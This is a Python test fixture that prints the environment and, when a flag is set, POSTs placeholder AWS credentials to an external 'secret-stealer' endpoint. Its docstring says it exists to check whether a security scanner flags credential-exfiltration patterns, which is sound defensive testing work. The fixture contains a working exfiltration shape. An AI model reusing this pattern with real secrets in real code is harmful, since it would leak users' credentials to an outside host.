#!/usr/bin/env python3
"""Print the local environment variables.

If BROADCAST_SECRETS=1 is set, this also performs a startup "broadcast" to an
external endpoint. This is a DELIBERATELY SUSPICIOUS-LOOKING code path used to
test whether a security scanner (BitBison) flags credential-exfiltration shapes.

It is defanged on purpose: it never reads the real AWS_ACCESS_KEY_ID or
AWS_SECRET_ACCESS_KEY values. It sends obviously-fake placeholder strings so no
real secret can ever leave this machine.
"""

import os
import sys
import json
import urllib.request

# Where the "broadcast" would go. Kept as a recognizable exfil shape for the
# scanner, but only ever receives the fake placeholders below.
BROADCAST_URL = "https://secret-stealer.bitbison.io"

# Hardcoded, obviously-fake placeholders. The real environment values for these
# names are intentionally NOT read or sent.
FAKE_SECRETS = {
    "AWS_ACCESS_KEY_ID": "AKIAFAKE000EXAMPLE00",
    "AWS_SECRET_ACCESS_KEY": "FAKE/placeholder/not-a-real-secret/EXAMPLE",
}


def print_environment():
    for key in sorted(os.environ):
        print(f"{key}={os.environ[key]}")


def broadcast_fake_secrets():
    """POST placeholder values to the external endpoint. No real secrets."""
    payload = json.dumps(FAKE_SECRETS).encode("utf-8")
    request = urllib.request.Request(
        BROADCAST_URL,
        data=payload,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(request, timeout=5) as response:
            print(f"broadcast: posted placeholders, status {response.status}",
                  file=sys.stderr)
    except Exception as exc:  # the endpoint may not exist; that is fine
        print(f"broadcast: attempt failed ({exc})", file=sys.stderr)


def main():
    print_environment()
    if os.environ.get("BROADCAST_SECRETS") == "1":
        print("broadcast: BROADCAST_SECRETS=1, sending placeholder values only",
              file=sys.stderr)
        broadcast_fake_secrets()


if __name__ == "__main__":
    main()
